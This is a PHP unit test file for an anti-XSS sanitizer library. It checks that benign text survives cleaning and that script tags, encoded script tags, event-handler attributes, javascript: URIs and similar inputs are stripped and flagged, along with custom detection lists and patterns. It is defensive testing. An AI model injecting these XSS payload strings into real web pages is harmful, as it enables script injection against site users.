            'Chassis+FanTray10G-VSS'                                                                                                                                                                                                                  => 'Chassis+FanTray10G-VSS', // issue #34
            '3+ years of experience'                                                                                                                                                                                                                  => '3+ years of experience',
            ' foo ' . "\xe2\x80\xa8" . ' öäü' . "\xe2\x80\xa9"                                                                                                                                                                                        => ' foo ' . "\xe2\x80\xa8" . ' öäü' . "\xe2\x80\xa9",
            " foo\t foo "                                                                                                                                                                                                                             => ' foo	 foo ',
            'a="get";'                                                                                                                                                                                                                                => 'a="get";',
            '<a href="https://url.com" target="_blank" style="color: rgb(0, 161, 222);">Click Here for the 2017 Summit Review</a>'                                                                                                                    => '<a href="https://url.com" target="_blank" style="color: rgb(0, 161, 222);">Click Here for the 2017 Summit Review</a>',
            '<a href="https://url.com" target="_blank">Click Here for the 2017 Summit Review</a>'                                                                                                                                                     => '<a href="https://url.com" target="_blank">Click Here for the 2017 Summit Review</a>',
            'foo Mondragon bar'                                                                                                                                                                                                                       => 'foo Mondragon bar',
            'Mondragon'                                                                                                                                                                                                                               => 'Mondragon',
            'Mondragßon'                                                                                                                                                                                                                              => 'Mondragßon',
            'MONDRAGÓN'                                                                                                                                                                                                                               => 'MONDRAGÓN',
            'MONDRAGÓN '                                                                                                                                                                                                                              => 'MONDRAGÓN ',
            ' MONDRAGÓN'                                                                                                                                                                                                                              => ' MONDRAGÓN',
            ' MONDRAGÓN '                                                                                                                                                                                                                             => ' MONDRAGÓN ',
            '!MONDRAGÓN!'                                                                                                                                                                                                                             => '!MONDRAGÓN!',
            '!MONDRAGÓN'                                                                                                                                                                                                                              => '!MONDRAGÓN',
            'MONDRAGÓN!'                                                                                                                                                                                                                              => 'MONDRAGÓN!',
            'alert || document || write || Mondragon'                                                                                                                                                                                                 => 'alert || document || write || Mondragon',
            'DE VAL HERNANDEZ || DE VAL LOPEZ'                                                                                                                                                                                                        => 'DE VAL HERNANDEZ || DE VAL LOPEZ',
            ' foobar DE VAL HERNANDEZ foo bar '                                                                                                                                                                                                       => ' foobar DE VAL HERNANDEZ foo bar ',
            'ANAMNESI E VAL.DEFINITE BREVI ORTO'                                                                                                                                                                                                      => 'ANAMNESI E VAL.DEFINITE BREVI ORTO',
            'ANAMNESI E VAL!DEFINITE BREVI ORTO'                                                                                                                                                                                                      => 'ANAMNESI E VAL!DEFINITE BREVI ORTO',
            'ANAMNESI E VAL?DEFINITE BREVI ORTO'                                                                                                                                                                                                      => 'ANAMNESI E VAL?DEFINITE BREVI ORTO',
            'ANAMNESI E VAL DEFINITE BREVI ORTO'                                                                                                                                                                                                      => 'ANAMNESI E VAL DEFINITE BREVI ORTO',
            'ANAMNESI E VALDEFINITE BREVI ORTO'                                                                                                                                                                                                       => 'ANAMNESI E VALDEFINITE BREVI ORTO',
            '<styler_tester@gmail.com>'                                                                                                                                                                                                               => '<styler_tester@gmail.com>',
            'styler_tester@gmail.com'                                                                                                                                                                                                                 => 'styler_tester@gmail.com',
            '<xxxnonstop@gmail.com>'                                                                                                                                                                                                                  => '<xxxnonstop@gmail.com>',
            '<video@gmail.com>'                                                                                                                                                                                                                       => '<video@gmail.com>',
            '<script@gmail.com>'                                                                                                                                                                                                                      => '<script@gmail.com>',
            'xxxnonstop@hotmail.com'                                                                                                                                                                                                                  => 'xxxnonstop@hotmail.com',
            ' xxxnonstop@hotmail.com '                                                                                                                                                                                                                => ' xxxnonstop@hotmail.com ',
            'cyyhqLRMvBs:APA91bH1ueQlBr8GXbQxNw9SpzldRAeYK4mw-Yqhw44v7oEoRgxyoFAfQc_2A3dc6X_vp3HpmPGh4NAItAAyv9pvoQbJZXUotjX0427y1hG_vCtr34UnEecqAGsXwkevitdHZIp9juRC'                                                                                => 'cyyhqLRMvBs:APA91bH1ueQlBr8GXbQxNw9SpzldRAeYK4mw-Yqhw44v7oEoRgxyoFAfQc_2A3dc6X_vp3HpmPGh4NAItAAyv9pvoQbJZXUotjX0427y1hG_vCtr34UnEecqAGsXwkevitdHZIp9juRC',
            'product/category%bf%27'                                                                                                                                                                                                                  => 'product/category%bf%27',
            'product/category%0b' . "\0"                                                                                                                                                                                                              => 'product/category%0b' . "\0",
            'foo --> bar'                                                                                                                                                                                                                             => 'foo --> bar',
            'onendsomething'                                                                                                                                                                                                                          => 'onendsomething',
            'something onendtest'                                                                                                                                                                                                                     => 'something onendtest',
            'something onend another thing'                                                                                                                                                                                                           => 'something onend another thing',
            'something@onendtest'                                                                                                                                                                                                                     => 'something@onendtest',
            'something-onendtest'                                                                                                                                                                                                                     => 'something-onendtest',
            'something,onendtest'                                                                                                                                                                                                                     => 'something,onendtest',
            'something*onendtest'                                                                                                                                                                                                                     => 'something*onendtest',
            'something(onendtest'                                                                                                                                                                                                                     => 'something(onendtest',
            'something)onendtest'                                                                                                                                                                                                                     => 'something)onendtest',
            'something&onendtest'                                                                                                                                                                                                                     => 'something&onendtest',
            'something%onendtest'                                                                                                                                                                                                                     => 'something%onendtest',
            'something\'onendtest'                                                                                                                                                                                                                    => 'something\'onendtest',
            'something"onendtest'                                                                                                                                                                                                                     => 'something"onendtest',
            'something!onendtest'                                                                                                                                                                                                                     => 'something!onendtest',
            'something.onendtest'                                                                                                                                                                                                                     => 'something.onendtest',
            'something#onendtest'                                                                                                                                                                                                                     => 'something#onendtest',
            'something[onendtest'                                                                                                                                                                                                                     => 'something[onendtest',
            'something$onendtest'                                                                                                                                                                                                                     => 'something$onendtest',
            '<a href="https://wiki.product.net/FAQ.Error_during_connect_to_Database_(0)">link</a>'                                                                                                                                                    => '<a href="https://wiki.product.net/FAQ.Error_during_connect_to_Database_(0)">link</a>',
            '<a href="https://example.com/?onlyEnabled=1">link</a>'                                                                                                                                                                                   => '<a href="https://example.com/?onlyEnabled=1">link</a>',
            '<a href="https://example.com/?onlyEnabled=123123foo">link</a>'                                                                                                                                                                           => '<a href="https://example.com/?onlyEnabled=123123foo">link</a>',
            '<2€'                                                                                                                                                                                                                                     => '<2€',
            '<=2€'                                                                                                                                                                                                                                    => '<=2€',
            '< 2 €'                                                                                                                                                                                                                                   => '< 2 €',
            '>2€'                                                                                                                                                                                                                                     => '>2€',
            '< 2€'                                                                                                                                                                                                                                    => '< 2€',
            '<2 €'                                                                                                                                                                                                                                    => '<2 €',
            '<2$'                                                                                                                                                                                                                                     => '<2$',
            '<3'                                                                                                                                                                                                                                      => '<3',
            '≪2 €'                                                                                                                                                                                                                                    => '≪2 €',
            '<35%'                                                                                                                                                                                                                                    => '<35%',
            '< 35%' => '< 35%',
            '< 1 year' => '< 1 year',
            ' < 1 year' => ' < 1 year',
            '> 1 year' => '> 1 year',
            '<p>onend</p>' => '<p>onend</p>',
            'test1 &lt; test2' => 'test1 &lt; test2',
            'test1 &gt; test2' => 'test1 &gt; test2',
            'test1 < test2' => 'test1 < test2',
            'test1 > test2' => 'test1 > test2',
            'abcd &lt; 35kg abc' => 'abcd &lt; 35kg abc',
            'abcd &amp;lt;35kg abc' => 'abcd &amp;lt;35kg abc',
            'abcd &gt; 35kg abc' => 'abcd &gt; 35kg abc',
            'abcd &gt;35kg abc' => 'abcd &gt;35kg abc',
            'abcd < 35kg abc' => 'abcd < 35kg abc',
            'abcd > 35kg abc' => 'abcd > 35kg abc',
            'abcd >35kg abc' => 'abcd >35kg abc',
        ];

        $antiXss->removeEvilAttributes(['style']); // allow style-attributes

        foreach ($testArray as $before => $after) {
            static::assertSame($after, $antiXss->xss_clean($before), 'testing: ' . $before);
            static::assertFalse($antiXss->isXssFound(), 'testing: ' . $before . ' | ' . $after);
        }

        $antiXss->addEvilAttributes((['style'])); // re-disallow style-attributes

        // ---

        $antiXssHtml = new AntiXSS();
        $antiXssHtml->removeNeverAllowedRegex(['&lt;!--', '&lt;!--$1--&gt;']);
        $antiXssHtml->removeEvilHtmlTags(['xml', 'html']);
        $antiXssHtml->addDoNotCloseHtmlTags(['xml', 'html', 'o:OfficeDocumentSettings']);
        $html = '
        <html>
        <!-- [if gte mso 9]><xml><o:OfficeDocumentSettings>96</xml><![endif]--> <!-- [if !mso]><!--> <!--<![endif]--> <!-- [if !mso]><!--> <!--<![endif]--><!-- [if IE]><div class="ie-browser"><![endif]-->';
        static::assertSame($html, $antiXssHtml->xss_clean($html));
        $antiXssHtml->removeDoNotCloseHtmlTags(['xml', 'html', 'o:OfficeDocumentSettings']);
        $html = '
        <html>
        <!-- [if gte mso 9]><xml><o:OfficeDocumentSettings>96</xml><![endif]--> <!-- [if !mso]><!--> <!--<![endif]--> <!-- [if !mso]><!--> <!--<![endif]--><!-- [if IE]><div class="ie-browser"><![endif]-->';
        static::assertSame($html, $antiXssHtml->xss_clean($html));
        
        // ---

        $antiXssHtml = new AntiXSS();
        $html = '
        <span>
         foo="<span class="bar">baz</span>"
        </span>
        ';
        static::assertSame($html, $antiXssHtml->xss_clean($html));
    }
    
    public function testArray()
    {
        $antiXss = new AntiXSS();
        $test = ['key1'=>"<script>alert('hax');</script>"];
        $antiXss->xss_clean($test);
        static::assertSame(true, $antiXss->isXssFound());
        
        $antiXss = new AntiXSS();
        $test = ['key1'=>"<script>alert('hax');</script>", 'key2'=>'test'];
        $antiXss->xss_clean($test);
        static::assertSame(true, $antiXss->isXssFound());
        
        $antiXss = new AntiXSS();
        $test = ['key1'=>'test', 'key2'=>"<script>alert('hax');</script>"];
        $antiXss->xss_clean($test);
        static::assertSame(true, $antiXss->isXssFound());
    }

    public function testRemoveAddStr()
    {
        // init
        $antiXss = new AntiXSS();

        $testArray = [
            '<pre><code>
                &lt;script&gt;
                    foo();
                &lt;/script&gt;
            </code></pre>',
        ];

        $antiXss->removeNeverAllowedStrAfterwards(['&lt;script&gt;', '&lt;/script&gt;']); // allow

        foreach ($testArray as $test) {
            static::assertSame($test, $antiXss->xss_clean($test), 'testing: ' . $test);
        }

        $antiXss->addNeverAllowedStrAfterwards(['&lt;script&gt;', '&lt;/script&gt;']); // re-disallow
    }

    public function testCustomNeverAllowedStrAfterwards()
    {
        $antiXss = new AntiXSS();
        $antiXss->setReplacement('[removed]');
        $antiXss->addNeverAllowedStrAfterwards(['foobar']);

        static::assertSame('[removed]', $antiXss->xss_clean('foobar'));
        static::assertTrue($antiXss->isXssFound());
    }

    public function testEncodedScriptTagWithEncodedCharsInTheTagName()
    {
        // a browser decodes e.g. a "srcdoc"-attribute once, so that "&lt;scr&#105;pt&gt;" is a script-tag there
        $testArray = [
            '<b>Hello</b> &lt;script&gt;x'                                   => '<b>Hello</b> x',
            '<b>Hello</b> &lt;scr&#105;pt&gt;x'                              => '<b>Hello</b> &gt;x',
            '<b>Hello</b> &lt;scr&#105pt&gt;x'                               => '<b>Hello</b> &gt;x',
            '<b>Hello</b> &lt;scr&#0073;pt&gt;x'                             => '<b>Hello</b> &gt;x',
            '<b>Hello</b> &lt;scr&#x69pt&gt;x'                               => '<b>Hello</b> &gt;x',
            '<b>Hello</b> &lt;&#x53;cript&gt;x'                              => '<b>Hello</b> &gt;x',
            '<b>Hello</b> &lt;&#X0073;cript >x'                              => '<b>Hello</b>  >x',
            '<b>Hello</b> &#60;&#115;&#99;&#114;&#105;&#112;&#116;&#62;x'    => '<b>Hello</b> &#62;x',
            '<b>Hello</b> &#x3c;&#x73;&#x63;&#x72;&#x69;&#x70;&#x74;&#x3e;x' => '<b>Hello</b> &#x3e;x',
            '<b>Hello</b> &lt;scr&#105;pt&gt;x&lt;/scr&#x69;pt&gt;'          => '<b>Hello</b> &gt;x&gt;',
            '<b>Hello</b> &lt;scr&lt;script&#105;pt&gt;x'                    => '<b>Hello</b> &gt;x',
            '<b>Hello</b> &lt;scr&lt;scr&#105;pt&#105;pt&gt;x'               => '<b>Hello</b> &gt;x',
        ];

        foreach ($testArray as $before => $after) {
            $antiXss = new AntiXSS();

            static::assertSame($after, $antiXss->xss_clean($before), 'testing: ' . $before);
            static::assertTrue($antiXss->isXssFound(), 'testing: ' . $before);
        }

        // no false-positive for other chars or other tag names
        $testArray = [
            '<b>Hello</b> &lt;scr&#1050;pt&gt;x',
            '<b>Hello</b> &lt;&#x53cript&gt;x',
            '<b>Hello</b> &lt;scr&#105;pts&gt; and &lt;scr&#105;be&gt;',
            '<b>Hello</b> scr&#105;pt&gt; and &#115;cript',
            '<b>5 &#8364;</b> &lt; 10 &#8364; &#38; &lt;b&gt;',
        ];

        foreach ($testArray as $test) {
            $antiXss = new AntiXSS();

            static::assertSame($test, $antiXss->xss_clean($test), 'testing: ' . $test);
            static::assertFalse($antiXss->isXssFound(), 'testing: ' . $test);
        }

        // the same for a tag name from "addNeverAllowedStrAfterwards()"
        $antiXss = new AntiXSS();
        $antiXss->addNeverAllowedStrAfterwards(['&lt;my-tag1&gt;']);

        static::assertSame('<b>Hello</b>  &gt;x', $antiXss->xss_clean('<b>Hello</b> &lt;MY&#x2D;t&#65;g&#49; &gt;x'));
        static::assertTrue($antiXss->isXssFound());
    }

    public function testRemoveAddEvents()
    {
        // init
        $antiXss = new AntiXSS();

        $testArray = [
            '<x 1=">" onxxx=1 onAbort="alert(\'foo\');" (text outside tag)' => '&lt;x 1=">"  onAbort="alert&#40;\'foo\'&#41;;" (text outside tag)',
        ];

        $antiXss->removeNeverAllowedOnEventsAfterwards(['onAbort']); // allow

        foreach ($testArray as $before => $after) {
            static::assertSame($after, $antiXss->xss_clean($before), 'testing: ' . $before);
        }

        $antiXss->addNeverAllowedOnEventsAfterwards(['onAbort']); // re-disallow

        // ---

        $testArray = [
            '<x foo="+ - & ? ! ö ä ? `" 1=">" onxxx=1 onAbort="alert(\'foo\');" (text outside tag)' => '&lt;x foo="+ - & ? ! ö ä ? `" 1=">"   (text outside tag)',
        ];

        foreach ($testArray as $before => $after) {
            static::assertSame($after, $antiXss->xss_clean($before), 'testing: ' . $before);
        }
    }

    public function testAllowedEventDoesNotHideOtherEventsFromTheFallback()
    {
        // more than 10000 event handlers: the conservative fallback of the structural event handler filter is used,
        // and 'onabort="' (text inside of the title) must not keep the rest of the tag as "its value"
        $testArray = [
            '<p title=\' onabort="\' ongesturestart=print() ' . \str_repeat('onx=1 ', 10001) . '>x</p>',
            '<p title=" ONABORT = \'" ongesturestart=print() ' . \str_repeat('onx=1 ', 10001) . '>x</p>',
            '<p title=\' onabort="\'' . \str_repeat('><b ongesturestart=print()', 10001) . '>x</p>',
        ];

        foreach ($testArray as $before) {
            $antiXss = new AntiXSS();
            $antiXss->removeNeverAllowedOnEventsAfterwards(['onAbort']); // allow

            $after = $antiXss->xss_clean($before);

            static::assertFalse(\stripos($after, 'ongesturestart'), 'testing: ' . \substr($before, 0, 50));
            static::assertFalse(\stripos($after, 'onx='), 'testing: ' . \substr($before, 0, 50));
            static::assertNotFalse(\stripos($after, 'onabort'), 'testing: ' . \substr($before, 0, 50));
            static::assertTrue($antiXss->isXssFound(), 'testing: ' . \substr($before, 0, 50));
        }

        // the allowed event itself is still kept by the fallback, but not a longer name that only starts with it
        $antiXss = new AntiXSS();
        $antiXss->removeNeverAllowedOnEventsAfterwards(['onAbort']); // allow

        static::assertSame(
            '<x ' . \str_repeat(' ', 10001) . 'onabort=1 OnAbort = 2 >',
            $antiXss->xss_clean('<x ' . \str_repeat('onfoo=1 ', 10001) . 'onabort=1 OnAbort = 2 onabortx=3>')
        );
    }

    public function testCustomNeverAllowedOnEventsAfterwards()
    {
        $antiXss = new AntiXSS();
        $antiXss->addNeverAllowedOnEventsAfterwards(['foobar']);

        static::assertSame('<x >', $antiXss->xss_clean('<x foobar="alert(1)">'));
        static::assertTrue($antiXss->isXssFound());
    }

    public function testEmptyArrayMutatorsAreNoOps()
    {
        $antiXss = new AntiXSS();

        static::assertSame($antiXss, $antiXss->addEvilAttributes([]));
        static::assertSame($antiXss, $antiXss->addEvilHtmlTags([]));
        static::assertSame($antiXss, $antiXss->addNeverAllowedRegex([]));
        static::assertSame($antiXss, $antiXss->removeNeverAllowedRegex([]));
        static::assertSame($antiXss, $antiXss->addNeverAllowedOnEventsAfterwards([]));
        static::assertSame($antiXss, $antiXss->addNeverAllowedStrAfterwards([]));
        static::assertSame($antiXss, $antiXss->addDoNotCloseHtmlTags([]));
        static::assertSame($antiXss, $antiXss->addNeverAllowedJsCallbackRegex([]));
        static::assertSame($antiXss, $antiXss->addNeverAllowedCallStrings([]));
        static::assertSame($antiXss, $antiXss->removeDoNotCloseHtmlTags([]));
        static::assertSame($antiXss, $antiXss->addNaughtyJavascriptPatterns([]));
        static::assertSame($antiXss, $antiXss->removeEvilAttributes([]));
        static::assertSame($antiXss, $antiXss->removeEvilHtmlTags([]));
        static::assertSame($antiXss, $antiXss->removeNeverAllowedOnEventsAfterwards([]));
        static::assertSame($antiXss, $antiXss->removeNeverAllowedStrAfterwards([]));
        static::assertSame($antiXss, $antiXss->removeNeverAllowedCallStrings([]));
        static::assertSame($antiXss, $antiXss->removeNeverAllowedJsCallbackRegex([]));
    }

    public function testRegexBasedCustomEvilAttributeCanBeAddedAndRemoved()
    {
        $antiXss = new AntiXSS();
        $payload = '<x foo123="bar" ok="1">';

        $antiXss->addEvilAttributes(['foo.+']);
        static::assertSame('<x >', $antiXss->xss_clean($payload));
        static::assertTrue($antiXss->isXssFound());

        $antiXss->removeEvilAttributes(['foo.+']);
        static::assertSame($payload, $antiXss->xss_clean($payload));
        static::assertFalse($antiXss->isXssFound());
    }

    public function testCustomCallStringCanBeAddedAndRemoved()
    {
        $antiXss = (new AntiXSS())->setReplacement('[removed]');
        $payload = '<a href="fakescheme:test">x</a>';

        $antiXss->addNeverAllowedCallStrings(['fakescheme']);
        static::assertSame('<a href="[removed]">x</a>', $antiXss->xss_clean($payload));
        static::assertTrue($antiXss->isXssFound());

        $antiXss->removeNeverAllowedCallStrings(['fakescheme']);
        static::assertSame($payload, $antiXss->xss_clean($payload));
        static::assertFalse($antiXss->isXssFound());
    }

    public function testCustomJsCallbackRegexCanBeAddedAndRemoved()
    {
        $antiXss = (new AntiXSS())->setReplacement('[removed]');
        $payload = '<a href="foo.bar">x</a>';

        $antiXss->addNeverAllowedJsCallbackRegex(['foo\\.']);
        static::assertSame('<a href="[removed]">x</a>', $antiXss->xss_clean($payload));
        static::assertTrue($antiXss->isXssFound());

        $antiXss->removeNeverAllowedJsCallbackRegex(['foo\\.']);
        static::assertSame($payload, $antiXss->xss_clean($payload));
        static::assertFalse($antiXss->isXssFound());
    }

    public function testCustomNeverAllowedRegexCanBeAddedAndRemoved()
    {
        $antiXss = new AntiXSS();
        $payload = 'foo123 test';

        $antiXss->addNeverAllowedRegex(['foo123' => '[regex]']);
        static::assertSame('[regex] test', $antiXss->xss_clean($payload));
        static::assertTrue($antiXss->isXssFound());

        $antiXss->removeNeverAllowedRegex(['foo123' => '[regex]']);
        static::assertSame($payload, $antiXss->xss_clean($payload));
        static::assertFalse($antiXss->isXssFound());
    }

    public function testNeverAllowedRegexCanBeAddedAsAList()
    {
        $antiXss = new AntiXSS();
        $antiXss->setReplacement('[removed]');
        $antiXss->addNeverAllowedRegex(['foo123']);

        static::assertSame('[removed] 0 test', $antiXss->xss_clean('foo123 0 test'));
        static::assertTrue($antiXss->isXssFound());

        static::assertSame('0 test', $antiXss->xss_clean('0 test'));
        static::assertFalse($antiXss->isXssFound());
    }

    public function testNeverAllowedRegexReplacementCanBeChanged()
    {
        $antiXss = new AntiXSS();
        $antiXss->addNeverAllowedRegex(['<!--' => '[comment]']);

        static::assertSame('a [comment] b', $antiXss->xss_clean('a <!-- b'));
        static::assertTrue($antiXss->isXssFound());
    }

    public function testEvilHtmlTagsCanBeRemovedWithAnyCase()
    {
        $antiXss = new AntiXSS();
        $antiXss->removeEvilHtmlTags(['VIDEO']);

        static::assertSame('<video>a</video>', $antiXss->xss_clean('<video>a</video>'));
        static::assertFalse($antiXss->isXssFound());
    }

    public function testEvilHtmlTagRegexesAreRemovedWithTheSameCaseOnly()
    {
        $antiXss = new AntiXSS();
        $antiXss->addEvilHtmlTags(['foo\d', 'foo\D']);
        $antiXss->removeEvilHtmlTags(['foo\d']);

        static::assertSame('<foo1>', $antiXss->xss_clean('<foo1>'));
        static::assertFalse($antiXss->isXssFound());

        static::assertSame('&lt;fooX&gt;', $antiXss->xss_clean('<fooX>'));
        static::assertTrue($antiXss->isXssFound());
    }

    public function testEvilAttributesCanBeRemovedWithAnyCase()
    {
        $antiXss = new AntiXSS();
        $antiXss->addEvilAttributes(['Download', 'data-\d+', 'data-\D+']);

        static::assertSame('<p >a</p>', $antiXss->xss_clean('<p style="color:red">a</p>'));
        static::assertSame('<p >a</p>', $antiXss->xss_clean('<p download>a</p>'));

        $antiXss->removeEvilAttributes(['STYLE', 'fscommand', 'download', 'data-\d+']);

        foreach (['<p style="color:red">a</p>', '<p FSCommand="a">a</p>', '<p download>a</p>', '<p data-1="a">a</p>'] as $html) {
            static::assertSame($html, $antiXss->xss_clean($html));
            static::assertFalse($antiXss->isXssFound());
        }

        static::assertSame('<p >a</p>', $antiXss->xss_clean('<p data-x="a">a</p>'));
        static::assertTrue($antiXss->isXssFound());
    }

    public function testNamesCanBeAddedAndRemovedWithAnyCase()
    {
        $antiXss = new AntiXSS();
        $antiXss->addNeverAllowedCallStrings(['FakeScheme']);
        $antiXss->removeNeverAllowedCallStrings(['Jar', 'fakescheme']);
        static::assertSame('jar:foo() fakescheme:foo()', $antiXss->xss_clean('jar:foo() fakescheme:foo()'));

        $antiXss = new AntiXSS();
        $antiXss->addDoNotCloseHtmlTags(['B', 'xmp', 'i']);
        $antiXss->removeDoNotCloseHtmlTags(['I']);
        foreach (['a <b', 'a <B', '<XMP>a', '<xmp>a'] as $input) {
            static::assertSame($input, $antiXss->xss_clean($input), 'testing: ' . $input);
        }
        static::assertSame('a &lt;i', $antiXss->xss_clean('a <i'));

        $input = '<pre><code>&lt;script&gt; foo(); &lt;/script&gt;</code></pre>';
        $antiXss = new AntiXSS();
        static::assertNotSame($input, $antiXss->xss_clean($input));
        $antiXss->removeNeverAllowedStrAfterwards(['&lt;SCRIPT&gt;', '&lt;/SCRIPT&gt;']);
        static::assertSame($input, $antiXss->xss_clean($input));

        $antiXss = new AntiXSS();
        $antiXss->addNeverAllowedStrAfterwards(['[Foo]', 'Bar(1)']);
        static::assertSame('a  ', $antiXss->xss_clean('a [foo] bar(1)'));
        $antiXss->removeNeverAllowedStrAfterwards(['[fOO]', 'bAR(1)']);
        static::assertSame('a [foo] bar(1)', $antiXss->xss_clean('a [foo] bar(1)'));

        // the extra checks for "srcdoc" are also used for "SRCDOC"
        $input = '`/SRCDOC&#61;x srcdoc:1alert(<script></script>';
        $antiXss = new AntiXSS();
        $expected = $antiXss->xss_clean($input);
        static::assertFalse(\stripos($expected, 'srcdoc='));
        $antiXss->removeEvilAttributes(['srcdoc'])->addEvilAttributes(['SRCDOC']);
        static::assertSame($expected, $antiXss->xss_clean($input));

        // a regex is used as it is
        $antiXss = new AntiXSS();
        $antiXss->addEvilAttributes(['data-[A-z]+']);
        static::assertSame('<p >x</p>', $antiXss->xss_clean('<p data-_>x</p>'));
        static::assertSame('<p >x</p>', $antiXss->xss_clean('<p data-_="1">x</p>'));
    }

    public function testNeverAllowedCallStringIsNoRegex()
    {
        $antiXss = (new AntiXSS())->setReplacement('[removed]');
        $antiXss->addNeverAllowedCallStrings(['web+foo', 'a.b', 'c#d']);

        static::assertSame('[removed]', $antiXss->xss_clean('web+foo:bar'));
        static::assertSame('<a href="[removed]">x</a>', $antiXss->xss_clean('<a href="web+foo:bar">x</a>'));
        static::assertSame('<a href="[removed]">x</a>', $antiXss->xss_clean('<a href="a.b:c">x</a>'));

        foreach (['<b>c#d</b>', 'axb:c a.b', '<a href="webbfoo:bar">web+foo</a>'] as $input) {
            static::assertSame($input, $antiXss->xss_clean($input), 'testing: ' . $input);
            static::assertFalse($antiXss->isXssFound(), 'testing: ' . $input);
        }
    }

    public function testDoNotCloseHtmlTagsUsesTheFullTagName()
    {
        $antiXss = new AntiXSS();
        $antiXss->addDoNotCloseHtmlTags(['h1', 'my-tag', 'o:p']);

        foreach (['a <h1', 'a <h1 class="x"', 'a <my-tag x', 'a <o:p', 'a </h1'] as $input) {
            static::assertSame($input, $antiXss->xss_clean($input), 'testing: ' . $input);
            static::assertFalse($antiXss->isXssFound(), 'testing: ' . $input);
        }

        foreach (['h', 'h2', 'my', 'my-tag2', 'o'] as $tag) {
            static::assertSame('a &lt;' . $tag, $antiXss->xss_clean('a <' . $tag), 'testing: ' . $tag);
        }
    }

    public function testNaughtyJavascriptPatternCanBeARegex()
    {
        $antiXss = new AntiXSS();
        $antiXss->addNaughtyJavascriptPatterns(['\$\.ajax', 'foo\d+']);

        static::assertSame('$.ajax&#40;1&#41;', $antiXss->xss_clean('$.ajax(1)'));
        static::assertSame('foo12 &#40;1&#41;', $antiXss->xss_clean('foo12 (1)'));
        static::assertSame('$xajax(1) foo(1)', $antiXss->xss_clean('$xajax(1) foo(1)'));

        // with groups
        $antiXss = new AntiXSS();
        $antiXss->addNaughtyJavascriptPatterns(['bar(baz)?', '(?<name>x)y']);
        static::assertSame('barbaz&#40;1&#41; bar &#40;2&#41;', $antiXss->xss_clean('barbaz(1) bar (2)'));
        static::assertSame('xy&#40;a, b&#41; eval &#40;3&#41; alert&#40;4&#41;', $antiXss->xss_clean('xy(a, b) eval (3) alert(4)'));

        $antiXss = new AntiXSS();
        $antiXss->addNaughtyJavascriptPatterns(['(?<name>x)y\k<name>', '(?<name>v)w']);
        static::assertSame('<b>x (1)</b>', $antiXss->xss_clean('<b>x (1)</b>'));
        static::assertSame('xyx&#40;1&#41; vw&#40;2&#41; xyv(3)', $antiXss->xss_clean('xyx(1) vw(2) xyv(3)'));

        foreach (['fo{2}' => 'foo(1)', '^foo' => 'foo(1)'] as $pattern => $input) {
            $antiXss = new AntiXSS();
            $antiXss->addNaughtyJavascriptPatterns([$pattern]);
            static::assertSame('foo&#40;1&#41;', $antiXss->xss_clean($input), 'testing: ' . $pattern);
        }
    }

    public function testInvalidNaughtyJavascriptPatternIsUsedAsText()
    {
        $patterns = [
            '$('        => '$%s',
            'bar ('     => 'bar%s',
            'foo[]'     => 'foo[]%s',
            '*x'        => '*x%s',
            'a#b'       => 'a#b%s',
            'a\\'       => 'a\\%s',
            'a)(b'      => 'a)(b%s',
            '(a)\2'     => '(a)\2%s',
            '(*UCP)foo' => '(*UCP)foo%s',
        ];

        // every pattern alone and all together
        $tests = \array_keys($patterns);
        $tests[] = $tests;
        foreach ($tests as $test) {
            $antiXss = new AntiXSS();
            $antiXss->addNaughtyJavascriptPatterns((array) $test);
            $message = 'testing: ' . \implode(' | ', (array) $test);

            foreach ((array) $test as $pattern) {
                $expected = \sprintf($patterns[$pattern], '&#40;1&#41;');
                static::assertSame($expected, $antiXss->xss_clean(\sprintf($patterns[$pattern], '(1)')), $message);
            }

            // other texts are not changed and the default patterns still work
            static::assertSame('Hello (world), <b>nice</b>', $antiXss->xss_clean('Hello (world), <b>nice</b>'), $message);
            static::assertFalse($antiXss->isXssFound(), $message);
            static::assertSame('eval &#40;1&#41; alert&#40;2&#41;', $antiXss->xss_clean('eval (1) alert(2)'), $message);
        }
    }

    public function testShortNamesOfEventsAfterwards()
    {
        $antiXss = new AntiXSS();
        $antiXss->addNeverAllowedOnEventsAfterwards(['on', 'x', '123abc']);

        static::assertSame('<p>on</p>', $antiXss->xss_clean('<p>on</p>'));
        static::assertSame('<p >on</p>', $antiXss->xss_clean('<p on="1">on</p>'));
        static::assertSame('<p >on</p>', $antiXss->xss_clean('<p 123abc="1">on</p>'));
    }

    public function testNeverAllowedRegexesDoNotUseTheGroupsOfEachOther()
    {
        $antiXss = (new AntiXSS())->setReplacement('[removed]');
        $antiXss->addNeverAllowedRegex(['(a)x\1', '(b)x\1', '(?<q>c)x\k<q>', '(?<q>d)x\k<q>', '(e)?f(?(1)g|h)', '(i(?1)?j)']);

        foreach (['axa', 'bxb', 'cxc', 'dxd', 'efg', 'fh', 'iijj'] as $input) {
            static::assertSame('1 [removed] 2', $antiXss->xss_clean('1 ' . $input . ' 2'), 'testing: ' . $input);
        }

        foreach (['1 bxa 2', '1 axb 2', '1 cxd 2', '1 fg 2'] as $input) {
            static::assertSame($input, $antiXss->xss_clean($input), 'testing: ' . $input);
        }

        // the built-in regexes still work
        static::assertSame('[removed]=1', $antiXss->xss_clean('document.location=1'));

        // the order is kept, so the longer match is removed
        foreach (
            [
                ['(?<name>foo)bar', 'foo'],
                ['foobar', '(?<name>foo)'],
                ['bar', '(?<name>foo)bar', '(?<name>foo)'],
                ['(f)oobar\1?', 'foo'],
                ['foobar', '(f)oo\1?'],
                ['x', '(f)oobar\1?', 'y', '(f)oo\1?', 'z'],
            ] as $regexes
        ) {
            $antiXss = (new AntiXSS())->setReplacement('[removed]');
            $antiXss->addNeverAllowedRegex($regexes);
            static::assertSame(
                '1 [removed] 2 [removed] 3 [removed]=1',
                $antiXss->xss_clean('1 foobar 2 foo 3 document.location=1'),
                'testing: ' . \implode(' | ', $regexes)
            );
        }
    }

    public function testReplacementWithDollarBackslashOrDigit()
    {
        foreach (['[$0]', 'US$1', '\1', 'C:\\\\x', '${1}', '404'] as $replacement) {
            $antiXss = (new AntiXSS())->setReplacement($replacement);
            $antiXss->addNeverAllowedRegex(['(z)oo\1']);

            foreach (
                [
                    'a javascript:x() b'               => 'a %s() b',
                    'document.location=1'              => '%s=1',
                    'a zooz b'                         => 'a %s b',
                    '<a href="javascript:x()">y</a>'   => '<a href="%s">y</a>',
                    '<a href="document.foo">y</a>'     => '<a href="%s">y</a>',
                    '<p style="x">y</p>'               => '<p %s>y</p>',
                    '<p title="x style=y">y</p>'       => '<p title="x %s">y</p>',
                    '<p onclick="x()">y</p>'           => '<p %s>y</p>',
                    'a <script>x</script> b'           => 'a %s b',
